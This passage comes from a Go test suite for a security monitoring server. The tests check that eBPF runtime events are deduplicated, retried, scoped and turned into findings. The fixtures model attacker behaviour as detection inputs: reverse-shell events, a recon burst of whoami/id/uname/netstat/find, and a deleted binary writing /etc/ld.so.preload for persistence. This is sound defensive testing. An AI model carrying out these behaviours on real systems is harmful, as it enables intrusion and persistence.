		client:      &http.Client{Jar: jar},
		store:       st,
		auth:        a,
		serverStore: faultStore,
		apiServer:   server,
	}
	return env
}

func (e *runtimeIngestEnv) currentNow() time.Time {
	e.nowMu.Lock()
	defer e.nowMu.Unlock()
	return e.now
}

func (e *runtimeIngestEnv) advance(d time.Duration) {
	e.nowMu.Lock()
	e.now = e.now.Add(d)
	e.nowMu.Unlock()
}

type runtimeIngestResponse struct {
	Accepted        int `json:"accepted"`
	FindingsCreated int `json:"findings_created"`
	Duplicates      int `json:"duplicates"`
}

func (e *runtimeIngestEnv) postRuntime(t *testing.T, events []models.RuntimeEvent, token string) (*http.Response, runtimeIngestResponse) {
	t.Helper()
	var out runtimeIngestResponse
	resp := e.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{"events": events}, token, &out)
	return resp, out
}

func (e *runtimeIngestEnv) runtimeFindings(t *testing.T) []models.Finding {
	t.Helper()
	var out struct {
		Findings []models.Finding `json:"findings"`
	}
	resp := e.request(http.MethodGet, "/api/v1/findings?category=runtime&status=open", nil, "", &out)
	requireStatus(t, resp, http.StatusOK)
	return out.Findings
}

func (e *runtimeIngestEnv) runtimeLogs(t *testing.T) models.LogQueryResult {
	t.Helper()
	var out models.LogQueryResult
	resp := e.request(http.MethodGet, "/api/v1/logs?source=ebpf&limit=200", nil, "", &out)
	requireStatus(t, resp, http.StatusOK)
	return out
}

func TestRuntimeIngestAtomicDedupAndPendingRetries(t *testing.T) {
	t.Run("fresh-only batch and lost-response duplicate replay", func(t *testing.T) {
		t.Parallel()
		env := newRuntimeIngestEnv(t)
		env.setupAdmin()
		_, token := env.enrollHost()
		event := runtimeReverseShellEvent()
		event.ID = "rte_fresh_1"
		event.Timestamp = env.currentNow()
		resp, out := env.postRuntime(t, []models.RuntimeEvent{event}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 || out.Duplicates != 0 {
			t.Fatalf("fresh response = %+v", out)
		}
		if logs := env.runtimeLogs(t); logs.Total != 1 || len(env.runtimeFindings(t)) != 1 {
			t.Fatalf("fresh persisted logs=%d findings=%d", logs.Total, len(env.runtimeFindings(t)))
		}
		resp, out = env.postRuntime(t, []models.RuntimeEvent{event}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 0 || out.FindingsCreated != 0 || out.Duplicates != 1 {
			t.Fatalf("replay response = %+v", out)
		}
		if logs := env.runtimeLogs(t); logs.Total != 1 {
			t.Fatalf("replay appended duplicate logs: total=%d", logs.Total)
		}
		if findings := env.runtimeFindings(t); len(findings) != 1 {
			t.Fatalf("replay changed findings: %+v", findings)
		}
	})

	t.Run("pending retry only does not re-append logs", func(t *testing.T) {
		t.Parallel()
		env := newRuntimeIngestEnv(t)
		env.setupAdmin()
		_, token := env.enrollHost()
		event := runtimeReverseShellEvent()
		event.ID = "rte_pending_only"
		event.Timestamp = env.currentNow()
		baseCalls := env.faultLog.calls()
		env.faultStore.failUpsert.Store(true)
		resp, _ := env.postRuntime(t, []models.RuntimeEvent{event}, token)
		requireStatus(t, resp, http.StatusInternalServerError)
		if calls := env.faultLog.calls(); calls != baseCalls+1 {
			t.Fatalf("log append calls = %d, want %d", calls, baseCalls+1)
		}
		if findings := env.runtimeFindings(t); len(findings) != 0 {
			t.Fatalf("findings persisted despite upsert failure: %+v", findings)
		}
		env.faultStore.failUpsert.Store(false)
		resp, out := env.postRuntime(t, []models.RuntimeEvent{event}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 || out.Duplicates != 0 {
			t.Fatalf("pending retry response = %+v", out)
		}
		if calls := env.faultLog.calls(); calls != baseCalls+1 {
			t.Fatalf("pending retry appended logs again: calls=%d, want %d", calls, baseCalls+1)
		}
		if logs := env.runtimeLogs(t); logs.Total != 1 {
			t.Fatalf("log total = %d, want 1", logs.Total)
		}
		if findings := env.runtimeFindings(t); len(findings) != 1 {
			t.Fatalf("findings = %+v, want 1", findings)
		}
	})

	t.Run("mixed fresh and pending batch", func(t *testing.T) {
		t.Parallel()
		env := newRuntimeIngestEnv(t)
		env.setupAdmin()
		_, token := env.enrollHost()
		pending := runtimeReverseShellEvent()
		pending.ID = "rte_mix_a"
		pending.Comm = "bash"
		pending.Timestamp = env.currentNow()
		baseCalls := env.faultLog.calls()
		env.faultStore.failUpsert.Store(true)
		resp, _ := env.postRuntime(t, []models.RuntimeEvent{pending}, token)
		requireStatus(t, resp, http.StatusInternalServerError)
		env.faultStore.failUpsert.Store(false)
		fresh := runtimeReverseShellEvent()
		fresh.ID = "rte_mix_b"
		fresh.Comm = "sh"
		fresh.PID = 5151
		fresh.Timestamp = env.currentNow()
		resp, out := env.postRuntime(t, []models.RuntimeEvent{pending, fresh}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 2 || out.FindingsCreated != 2 || out.Duplicates != 0 {
			t.Fatalf("mixed response = %+v", out)
		}
		if calls := env.faultLog.calls(); calls != baseCalls+2 {
			t.Fatalf("log append calls = %d, want %d", calls, baseCalls+2)
		}
		if logs := env.runtimeLogs(t); logs.Total != 2 {
			t.Fatalf("log total = %d, want 2", logs.Total)
		}
		if findings := env.runtimeFindings(t); len(findings) != 2 {
			t.Fatalf("findings = %d, want 2", len(findings))
		}
	})

	t.Run("same batch duplicates count once", func(t *testing.T) {
		t.Parallel()
		env := newRuntimeIngestEnv(t)
		env.setupAdmin()
		_, token := env.enrollHost()
		event := runtimeReverseShellEvent()
		event.ID = "rte_same_batch"
		event.Timestamp = env.currentNow()
		resp, out := env.postRuntime(t, []models.RuntimeEvent{event, event}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 || out.Duplicates != 1 {
			t.Fatalf("same-batch duplicate response = %+v", out)
		}
		if logs := env.runtimeLogs(t); logs.Total != 1 {
			t.Fatalf("log total = %d, want 1", logs.Total)
		}
		if findings := env.runtimeFindings(t); len(findings) != 1 {
			t.Fatalf("findings = %d, want 1", len(findings))
		}
	})
}

func TestRuntimeIngestLogAppendFailureRollsBackAndRetries(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	_, token := env.enrollHost()
	probes := []string{"whoami", "id", "uname", "ip", "netstat", "find"}
	events := make([]models.RuntimeEvent, 0, len(probes))
	base := env.currentNow()
	for i, probe := range probes {
		events = append(events, models.RuntimeEvent{
			ID:        "rte_probe_" + probe,
			Kind:      models.RuntimeKindExec,
			Timestamp: base.Add(time.Duration(i) * time.Second),
			UID:       1000,
			Comm:      probe,
			PID:       uint32(100 + i),
		})
	}
	baseCalls := env.faultLog.calls()
	env.faultLog.setFailAppend(true)
	resp, _ := env.postRuntime(t, events, token)
	requireStatus(t, resp, http.StatusInternalServerError)
	if logs := env.runtimeLogs(t); logs.Total != 0 {
		t.Fatalf("failed append persisted %d logs", logs.Total)
	}
	if findings := env.runtimeFindings(t); len(findings) != 0 {
		t.Fatalf("failed append persisted findings: %+v", findings)
	}
	env.faultLog.setFailAppend(false)
	resp, out := env.postRuntime(t, events, token)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != len(events) || out.Duplicates != 0 || out.FindingsCreated < 1 {
		t.Fatalf("retry response = %+v", out)
	}
	logs := env.runtimeLogs(t)
	if logs.Total != len(events)+1 {
		t.Fatalf("log total = %d, want %d (no double counting)", logs.Total, len(events)+1)
	}
	probeLogs := 0
	for _, logEvent := range logs.Events {
		if strings.HasPrefix(logEvent.ID, "rte_probe_") {
			probeLogs++
		}
	}
	if probeLogs != len(events) {
		t.Fatalf("probe logs = %d, want %d", probeLogs, len(events))
	}
	if calls := env.faultLog.calls(); calls != baseCalls+2 {
		t.Fatalf("log append calls = %d, want %d", calls, baseCalls+2)
	}
	foundRecon := false
	for _, finding := range env.runtimeFindings(t) {
		if finding.RuleID == ebpf.RuleAgenticReconBurst {
			foundRecon = true
		}
	}
	if !foundRecon {
		t.Fatal("behavioral recon burst alert was lost after rollback retry")
	}
}

func TestRuntimeIngestUpsertRetryAcrossExpiryBoundary(t *testing.T) {
	t.Parallel()
	t.Run("static finding survives expiry boundary", func(t *testing.T) {
		env := newRuntimeIngestEnv(t)
		env.setupAdmin()
		_, token := env.enrollHost()
		firstNow := env.currentNow()
		event := runtimeReverseShellEvent()
		event.ID = "rte_upsert_expiry"
		event.Timestamp = firstNow
		event.Args += " --password supersecret"
		baseCalls := env.faultLog.calls()
		env.faultStore.failUpsert.Store(true)
		resp, _ := env.postRuntime(t, []models.RuntimeEvent{event}, token)
		requireStatus(t, resp, http.StatusInternalServerError)
		if logs := env.runtimeLogs(t); logs.Total != 1 {
			t.Fatalf("log total = %d, want 1", logs.Total)
		}
		if findings := env.runtimeFindings(t); len(findings) != 0 {
			t.Fatalf("findings persisted on failed upsert: %+v", findings)
		}
		firstAttempt := env.faultStore.findingsSnapshot()
		if len(firstAttempt) != 1 {
			t.Fatalf("first upsert findings = %d, want 1", len(firstAttempt))
		}
		env.advance(6 * time.Minute)
		env.faultStore.failUpsert.Store(false)
		resp, out := env.postRuntime(t, []models.RuntimeEvent{event}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 || out.Duplicates != 0 {
			t.Fatalf("retry past expiry response = %+v", out)
		}
		retryAttempt := env.faultStore.findingsSnapshot()
		if len(retryAttempt) != 1 {
			t.Fatalf("retry upsert findings = %d, want 1", len(retryAttempt))
		}
		if retryAttempt[0].ID != firstAttempt[0].ID ||
			retryAttempt[0].Fingerprint != firstAttempt[0].Fingerprint ||
			retryAttempt[0].RuleID != firstAttempt[0].RuleID ||
			!retryAttempt[0].FirstSeenAt.Equal(firstAttempt[0].FirstSeenAt) ||
			!reflect.DeepEqual(retryAttempt[0].Evidence, firstAttempt[0].Evidence) {
			t.Fatalf("pending retry findings not preserved: first=%+v retry=%+v", firstAttempt[0], retryAttempt[0])
		}
		if !retryAttempt[0].FirstSeenAt.Equal(firstNow) {
			t.Fatalf("preserved FirstSeenAt = %s, want %s", retryAttempt[0].FirstSeenAt, firstNow)
		}
		if !retryAttempt[0].LastSeenAt.Equal(firstNow.Add(6 * time.Minute)) {
			t.Fatalf("refreshed LastSeenAt = %s, want %s", retryAttempt[0].LastSeenAt, firstNow.Add(6*time.Minute))
		}
		if calls := env.faultLog.calls(); calls != baseCalls+1 {
			t.Fatalf("log append calls = %d, want %d", calls, baseCalls+1)
		}
		if logs := env.runtimeLogs(t); logs.Total != 1 {
			t.Fatalf("log total = %d, want 1", logs.Total)
		}
		findings := env.runtimeFindings(t)
		if len(findings) != 1 {
			t.Fatalf("findings = %d, want 1", len(findings))
		}
		finding := findings[0]
		if finding.RuleID != ebpf.RuleReverseShell {
			t.Fatalf("rule = %q, want %q", finding.RuleID, ebpf.RuleReverseShell)
		}
		if finding.ID != retryAttempt[0].ID {
			t.Fatalf("persisted finding ID = %q, want preserved %q", finding.ID, retryAttempt[0].ID)
		}
		if !finding.LastSeenAt.Equal(firstNow.Add(6 * time.Minute)) {
			t.Fatalf("LastSeenAt = %s, want %s", finding.LastSeenAt, firstNow.Add(6*time.Minute))
		}
		blob, err := json.Marshal(finding)
		if err != nil {
			t.Fatalf("marshal finding: %v", err)
		}
		if strings.Contains(string(blob), "supersecret") || !strings.Contains(string(blob), "[REDACTED]") {
			t.Fatalf("pending finding was not scrubbed: %s", blob)
		}
		resp, out = env.postRuntime(t, []models.RuntimeEvent{event}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 0 || out.Duplicates != 1 || out.FindingsCreated != 0 {
			t.Fatalf("post-success replay response = %+v", out)
		}
		if got := env.runtimeFindings(t); len(got) != 1 || got[0].ID != finding.ID {
			t.Fatalf("finding changed after duplicate replay: %+v", got)
		}
	})

	t.Run("behavioral pending findings survive policy change and observations", func(t *testing.T) {
		env := newRuntimeIngestEnv(t)
		env.setupAdmin()
		hostID, token := env.enrollHost()
		firstNow := env.currentNow()
		probes := []string{"whoami", "id", "uname", "ip", "netstat", "find"}
		events := make([]models.RuntimeEvent, 0, len(probes))
		for i, probe := range probes {
			events = append(events, models.RuntimeEvent{
				ID:        "rte_upsert_probe_" + probe,
				Kind:      models.RuntimeKindExec,
				Timestamp: firstNow.Add(time.Duration(i) * time.Second),
				UID:       1000,
				Comm:      probe,
				PID:       uint32(200 + i),
			})
		}
		baseCalls := env.faultLog.calls()
		env.faultStore.failUpsert.Store(true)
		resp, _ := env.postRuntime(t, events, token)
		requireStatus(t, resp, http.StatusInternalServerError)
		if findings := env.runtimeFindings(t); len(findings) != 0 {
			t.Fatalf("findings persisted on failed upsert: %+v", findings)
		}
		firstAttempt := env.faultStore.findingsSnapshot()
		if len(firstAttempt) != 1 {
			t.Fatalf("first upsert findings = %d, want 1: %+v", len(firstAttempt), firstAttempt)
		}
		if firstAttempt[0].RuleID != ebpf.RuleAgenticReconBurst {
			t.Fatalf("first upsert rule = %q, want %q", firstAttempt[0].RuleID, ebpf.RuleAgenticReconBurst)
		}
		firstBehavioral := firstAttempt[0]
		firstLogs := env.runtimeLogs(t)
		syntheticEventID := ""
		for _, logEvent := range firstLogs.Events {
			if logEvent.Fields["rule_id"] == ebpf.RuleAgenticReconBurst {
				syntheticEventID = logEvent.ID
			}
		}
		sum := sha256.Sum256([]byte(models.DefaultWorkspaceID + "\x00" + hostID + "\x00" + "rte_upsert_probe_find" + "\x00" + ebpf.RuleAgenticReconBurst))
		wantSyntheticID := "rte_" + hex.EncodeToString(sum[:12])
		if syntheticEventID != wantSyntheticID {
			t.Fatalf("synthetic event ID = %q, want %q", syntheticEventID, wantSyntheticID)
		}
		if calls := env.faultLog.calls(); calls != baseCalls+1 {
			t.Fatalf("initial log append calls = %d, want %d", calls, baseCalls+1)
		}

		resp = env.request(http.MethodPut, "/api/v1/policy", map[string]any{
			"runtime_allowlist": []string{"runtime-agentic-recon-burst:find"},
		}, "", nil)
		requireStatus(t, resp, http.StatusOK)
		env.faultStore.failUpsert.Store(false)
		intervening := models.RuntimeEvent{
			ID:        "rte_intervening",
			Kind:      models.RuntimeKindExec,
			Timestamp: firstNow.Add(2 * time.Second),
			PID:       7777,
			UID:       1000,
			Comm:      "evil",
			Exe:       "/dev/shm/intervening",
		}
		resp, out := env.postRuntime(t, []models.RuntimeEvent{intervening}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.FindingsCreated < 1 {
			t.Fatalf("intervening observation response = %+v", out)
		}
		beforeRetryLogs := env.runtimeLogs(t)
		callsBeforeRetry := env.faultLog.calls()

		resp, out = env.postRuntime(t, events, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 || out.Duplicates != 5 {
			t.Fatalf("pending retry response = %+v", out)
		}
		if calls := env.faultLog.calls(); calls != callsBeforeRetry {
			t.Fatalf("pending retry appended logs: calls=%d, want %d", calls, callsBeforeRetry)
		}
		afterRetryLogs := env.runtimeLogs(t)
		if afterRetryLogs.Total != beforeRetryLogs.Total {
			t.Fatalf("pending retry changed log total: before=%d after=%d", beforeRetryLogs.Total, afterRetryLogs.Total)
		}
		syntheticMatches := 0
		for _, logEvent := range afterRetryLogs.Events {
			if logEvent.Fields["rule_id"] == ebpf.RuleAgenticReconBurst {
				syntheticMatches++
				if logEvent.ID != wantSyntheticID {
					t.Fatalf("synthetic event ID changed: got %q, want %q", logEvent.ID, wantSyntheticID)
				}
			}
		}
		if syntheticMatches != 1 {
			t.Fatalf("synthetic behavioral log events = %d, want 1", syntheticMatches)
		}

		retryAttempt := env.faultStore.findingsSnapshot()
		if len(retryAttempt) != 1 {
			t.Fatalf("retry upsert findings = %d, want 1: %+v", len(retryAttempt), retryAttempt)
		}
		retriedBehavioral := retryAttempt[0]
		if retriedBehavioral.ID != firstBehavioral.ID ||
			retriedBehavioral.Fingerprint != firstBehavioral.Fingerprint ||
			retriedBehavioral.RuleID != firstBehavioral.RuleID {
			t.Fatalf("pending behavioral identity changed: first=%+v retry=%+v", firstBehavioral, retriedBehavioral)
		}
		if !retriedBehavioral.FirstSeenAt.Equal(firstBehavioral.FirstSeenAt) ||
			!reflect.DeepEqual(retriedBehavioral.Evidence, firstBehavioral.Evidence) {
			t.Fatalf("pending behavioral metadata changed: first=%+v retry=%+v", firstBehavioral, retriedBehavioral)
		}
		persisted := env.runtimeFindings(t)
		persistedIDs := make(map[string]models.Finding, len(persisted))
		for _, finding := range persisted {
			persistedIDs[finding.ID] = finding
		}
		gotBehavioral, ok := persistedIDs[retriedBehavioral.ID]
		if !ok || gotBehavioral.Fingerprint != firstBehavioral.Fingerprint || gotBehavioral.RuleID != ebpf.RuleAgenticReconBurst {
			t.Fatalf("behavioral pending finding not persisted with identity: %+v", gotBehavioral)
		}
	})
}

func TestRuntimeIngestConcurrentRetriesAndScopeIsolation(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	_, token := env.enrollHost()
	event := runtimeReverseShellEvent()
	event.ID = "rte_concurrent"
	event.Timestamp = env.currentNow()
	env.faultStore.failUpsert.Store(true)
	resp, _ := env.postRuntime(t, []models.RuntimeEvent{event}, token)
	requireStatus(t, resp, http.StatusInternalServerError)
	env.faultStore.failUpsert.Store(false)
	body, err := json.Marshal(map[string]any{"events": []models.RuntimeEvent{event}})
	if err != nil {
		t.Fatalf("marshal body: %v", err)
	}
	const workers = 8
	results := make([]runtimeIngestResponse, workers)
	statuses := make([]int, workers)
	var wg sync.WaitGroup
	client := &http.Client{}
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			req, err := http.NewRequest(http.MethodPost, env.server.URL+"/api/v1/agent/runtime", bytes.NewReader(body))
			if err != nil {
				t.Errorf("build request: %v", err)
				return
			}
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("Authorization", "Bearer "+token)
			resp, err := client.Do(req)
			if err != nil {
				t.Errorf("do request: %v", err)
				return
			}
			raw, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			statuses[idx] = resp.StatusCode
			if resp.StatusCode == http.StatusOK {
				_ = json.Unmarshal(raw, &results[idx])
			}
		}(i)
	}
	wg.Wait()
	accepted, findingsCreated, duplicates := 0, 0, 0
	for i := 0; i < workers; i++ {
		if statuses[i] != http.StatusOK {
			t.Fatalf("worker %d status = %d, want 200", i, statuses[i])
		}
		accepted += results[i].Accepted
		findingsCreated += results[i].FindingsCreated
		duplicates += results[i].Duplicates
	}
	if accepted != 1 || findingsCreated != 1 || duplicates != workers-1 {
		t.Fatalf("concurrent retries accepted=%d findings=%d duplicates=%d", accepted, findingsCreated, duplicates)
	}
	if logs := env.runtimeLogs(t); logs.Total != 1 {
		t.Fatalf("log total = %d, want 1", logs.Total)
	}
	if findings := env.runtimeFindings(t); len(findings) != 1 {
		t.Fatalf("findings = %d, want 1", len(findings))
	}
}

func TestRuntimeIngestHostAndWorkspaceIsolation(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	hostA, tokenA := env.enrollNamedHost("host-a")
	hostB, tokenB := env.enrollNamedHost("host-b")
	event := runtimeReverseShellEvent()
	event.ID = "rte_scope_same"
	event.Timestamp = env.currentNow()
	for i, tok := range []string{tokenA, tokenB} {
		resp, out := env.postRuntime(t, []models.RuntimeEvent{event}, tok)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 || out.Duplicates != 0 {
			t.Fatalf("host %d ingest = %+v", i, out)
		}
	}
	findings := env.runtimeFindings(t)
	if len(findings) != 2 {
		t.Fatalf("findings across hosts = %d, want 2", len(findings))
	}
	byHost := map[string]int{}
	for _, f := range findings {
		byHost[f.HostID]++
	}
	if byHost[hostA] != 1 || byHost[hostB] != 1 {
		t.Fatalf("findings host distribution = %v", byHost)
	}

	wsB := env.createWorkspace(t, "Team B", "teamb")
	var tokenResp struct {
		RawToken string `json:"raw_token"`
	}
	resp := env.wsRequest(env.client, http.MethodPost, "/api/v1/enrollment-tokens", map[string]any{"label": "team-b"}, "", wsB, &tokenResp)
	requireStatus(t, resp, http.StatusCreated)
	var enroll struct {
		HostID     string `json:"host_id"`
		AgentToken string `json:"agent_token"`
	}
	resp = env.request(http.MethodPost, "/api/v1/ingest/enroll", map[string]any{
		"enrollment_token": tokenResp.RawToken,
		"hostname":         "host-wsb",
		"os":               "linux",
		"distro":           "ubuntu",
		"distro_version":   "24.04",
		"kernel":           "6.8",
		"arch":             "amd64",
		"agent_version":    "0.1.0",
		"ips":              []string{"10.0.0.10"},
	}, "", &enroll)
	requireStatus(t, resp, http.StatusOK)
	resp, out := env.postRuntime(t, []models.RuntimeEvent{event}, enroll.AgentToken)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != 1 || out.FindingsCreated != 1 || out.Duplicates != 0 {
		t.Fatalf("workspace B ingest with same event ID = %+v", out)
	}
	resp, out = env.postRuntime(t, []models.RuntimeEvent{event}, enroll.AgentToken)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != 0 || out.Duplicates != 1 {
		t.Fatalf("workspace B replay = %+v", out)
	}
}

func TestRuntimeIngestHistoricalAndPreloadEvidence(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	_, token := env.enrollHost()
	now := env.currentNow()

	delayedTS := now.Add(-10 * time.Minute)
	delayed := runtimeReverseShellEvent()
	delayed.ID = "rte_hist_delayed"
	delayed.Timestamp = delayedTS
	resp, out := env.postRuntime(t, []models.RuntimeEvent{delayed}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.FindingsCreated != 1 {
		t.Fatalf("delayed event response = %+v", out)
	}
	clampedTS := now.Add(-8 * 24 * time.Hour)
	clamped := runtimeReverseShellEvent()
	clamped.ID = "rte_hist_clamped"
	clamped.Timestamp = clampedTS
	clamped.Comm = "dash"
	resp, out = env.postRuntime(t, []models.RuntimeEvent{clamped}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.FindingsCreated != 1 {
		t.Fatalf("clamped event response = %+v", out)
	}
	findings := env.runtimeFindings(t)
	if len(findings) != 2 {
		t.Fatalf("historical findings = %d, want 2", len(findings))
	}
	for _, finding := range findings {
		switch finding.Service {
		case "bash":
			if finding.Evidence["historical"] != true {
				t.Fatalf("delayed evidence historical = %#v, want true", finding.Evidence["historical"])
			}
			if finding.Evidence["event_timestamp"] != delayedTS.UTC().Format(time.RFC3339Nano) {
				t.Fatalf("delayed event_timestamp = %#v, want %s", finding.Evidence["event_timestamp"], delayedTS.UTC().Format(time.RFC3339Nano))
			}
			if _, ok := finding.Evidence["timestamp_clamped"]; ok {
				t.Fatalf("delayed event unexpectedly clamped: %+v", finding.Evidence)
			}
		case "dash":
			if finding.Evidence["historical"] != true || finding.Evidence["timestamp_clamped"] != true {
				t.Fatalf("clamped evidence flags = %+v", finding.Evidence)
			}
			if finding.Evidence["event_timestamp"] != clampedTS.UTC().Format(time.RFC3339Nano) {
				t.Fatalf("clamped event_timestamp = %#v, want %s", finding.Evidence["event_timestamp"], clampedTS.UTC().Format(time.RFC3339Nano))
			}
		default:
			t.Fatalf("unexpected finding service %q", finding.Service)
		}
	}
	logs := env.runtimeLogs(t)
	clampedLogFound := false
	for _, logEvent := range logs.Events {
		if logEvent.ID == "rte_hist_clamped" {
			clampedLogFound = true
			if !logEvent.Timestamp.Equal(now.Add(-7 * 24 * time.Hour)) {
				t.Fatalf("clamped log timestamp = %s, want %s", logEvent.Timestamp, now.Add(-7*24*time.Hour))
			}
		}
	}
	if !clampedLogFound {
		t.Fatal("clamped historical log event not found")
	}

	preload := models.RuntimeEvent{
		ID:         "rte_preload_1",
		Timestamp:  now,
		Kind:       models.RuntimeKindFileOpen,
		PID:        777,
		UID:        0,
		Comm:       "bash",
		Exe:        "/usr/bin/bash",
		ExeDeleted: true,
		FilePath:   "/etc/ld.so.preload",
		OpenFlags:  0x41,
	}
	resp, out = env.postRuntime(t, []models.RuntimeEvent{preload}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.FindingsCreated < 1 {
		t.Fatalf("preload response = %+v", out)
	}
	var preloadFinding *models.Finding
	for _, finding := range env.runtimeFindings(t) {
		if finding.RuleID == ebpf.RulePreloadPersistence {
			copied := finding
			preloadFinding = &copied
			break
		}
	}
	if preloadFinding == nil {
		t.Fatal("preload persistence finding not created")
	}
	if !strings.Contains(preloadFinding.Description, "and attempted to open /etc/ld.so.preload for writing") {
		t.Fatalf("preload description = %q", preloadFinding.Description)
	}
	if preloadFinding.Evidence["exe_deleted"] != true {
		t.Fatalf("preload exe_deleted evidence = %#v", preloadFinding.Evidence["exe_deleted"])
	}
	if preloadFinding.Evidence["open_flags"] != float64(0x41) {
		t.Fatalf("preload open_flags evidence = %#v, want 65", preloadFinding.Evidence["open_flags"])
	}
	foundLog := false
	for _, logEvent := range env.runtimeLogs(t).Events {
		if logEvent.ID != "rte_preload_1" {
			continue
		}
		foundLog = true
		if logEvent.Fields["exe_deleted"] != "true" || logEvent.Fields["open_flags"] != "65" {
			t.Fatalf("preload log fields = %+v", logEvent.Fields)
		}
	}
	if !foundLog {
		t.Fatal("preload log event not found")
	}
	var eventsResp models.RuntimeEventsResponse
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?rule_id="+ebpf.RulePreloadPersistence, nil, "", &eventsResp)
	requireStatus(t, resp, http.StatusOK)
	if len(eventsResp.Events) != 1 {
		t.Fatalf("preload runtime events = %d, want 1", len(eventsResp.Events))
	}
	gotEvent := eventsResp.Events[0]
	if !gotEvent.ExeDeleted || gotEvent.OpenFlags != 0x41 || gotEvent.FilePath != "/etc/ld.so.preload" {
		t.Fatalf("preload runtime event round trip = %+v", gotEvent)
	}
}

func TestBehavioralAuthBurstMoveAndDeleteReset(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	wsB := env.createWorkspace(t, "Team B", "teamb")

	sshFailuresAt := func(hostname, srcIP string, count int, at time.Time) []models.SecurityLogEvent {
		events := sshFailureEvents(hostname, srcIP, count)
		for i := range events {
			events[i].Timestamp = at
		}
		return events
	}

	hasChain := func(wsID, hostID string) bool {
		t.Helper()
		findings, err := env.store.ListFindings(context.Background(), wsID, store.FindingFilter{
			HostID: hostID,
			Status: models.FindingStatusOpen,
		})
		if err != nil {
			t.Fatalf("ListFindings(%s): %v", wsID, err)
		}
		for _, f := range findings {
			if f.RuleID == ebpf.RuleAgenticAttackChain {
				return true
			}
		}
		return false
	}

	now := time.Now().UTC()
	env.nowMu.Lock()
	env.now = now
	env.nowMu.Unlock()

	// Same-workspace no-op move must preserve behavioral state.
	noopHost, noopToken := env.enrollHost()
	resp := env.request(http.MethodPost, "/api/v1/agent/logs", map[string]any{
		"events": sshFailuresAt("host-noop", "203.0.113.9", 10, now),
	}, noopToken, nil)
	requireStatus(t, resp, http.StatusOK)
	if !env.apiServer.HasBehavioralHostForTest(noopHost) {
		t.Fatal("expected behavioral state after auth burst")
	}
	resp = env.request(http.MethodPost, "/api/v1/hosts/"+noopHost+"/move", map[string]any{
		"target_workspace_id": models.DefaultWorkspaceID,
	}, "", nil)
	requireStatus(t, resp, http.StatusOK)
	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{
		"events": []models.RuntimeEvent{{
			ID:        "rte_noop_outbound_1",
			Kind:      models.RuntimeKindNetConnect,
			Timestamp: now,
			Comm:      "redis-server",
			DestIP:    "198.51.100.42",
			DestPort:  443,
		}},
	}, noopToken, nil)
	requireStatus(t, resp, http.StatusOK)
	if !hasChain(models.DefaultWorkspaceID, noopHost) {
		t.Fatal("same-workspace no-op move unexpectedly cleared behavioral state")
	}

	// Round-trip cross-workspace move (default -> wsB -> default) proves ResetHost clears state.
	moveHost, moveToken := env.enrollHost()
	resp = env.request(http.MethodPost, "/api/v1/agent/logs", map[string]any{
		"events": sshFailuresAt("host-move", "203.0.113.10", 10, now),
	}, moveToken, nil)
	requireStatus(t, resp, http.StatusOK)
	if !env.apiServer.HasBehavioralHostForTest(moveHost) {
		t.Fatal("expected behavioral state immediately before cross-workspace move")
	}
	resp = env.request(http.MethodPost, "/api/v1/hosts/"+moveHost+"/move", map[string]any{
		"target_workspace_id": wsB,
	}, "", nil)
	requireStatus(t, resp, http.StatusOK)
	if env.apiServer.HasBehavioralHostForTest(moveHost) {
		t.Fatal("cross-workspace move did not reset behavioral host state")
	}
	resp = env.wsRequest(env.client, http.MethodPost, "/api/v1/hosts/"+moveHost+"/move", map[string]any{
		"target_workspace_id": models.DefaultWorkspaceID,
	}, "", wsB, nil)
	requireStatus(t, resp, http.StatusOK)
	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{
		"events": []models.RuntimeEvent{{
			ID:        "rte_move_outbound_1",
			Kind:      models.RuntimeKindNetConnect,
			Timestamp: now,
			Comm:      "redis-server",
			DestIP:    "198.51.100.42",
			DestPort:  443,
		}},
	}, moveToken, nil)
	requireStatus(t, resp, http.StatusOK)
	if hasChain(models.DefaultWorkspaceID, moveHost) {
		t.Fatal("stale auth-burst state survived cross-workspace round-trip move")
	}
	if !env.apiServer.HasBehavioralHostForTest(moveHost) {
		t.Fatal("expected behavioral state immediately before DeleteHost")
	}

	// DeleteHost must clear behavioral state for the deleted host.
	resp = env.request(http.MethodDelete, "/api/v1/hosts/"+moveHost, nil, "", nil)
	requireStatus(t, resp, http.StatusOK)
	if env.apiServer.HasBehavioralHostForTest(moveHost) {
		t.Fatal("DeleteHost did not clear behavioral host state")
	}

	// DeleteWorkspace must clear behavioral state for hosts in the deleted workspace only.
	wsHost, wsToken := env.enrollHost()
	resp = env.request(http.MethodPost, "/api/v1/hosts/"+wsHost+"/move", map[string]any{
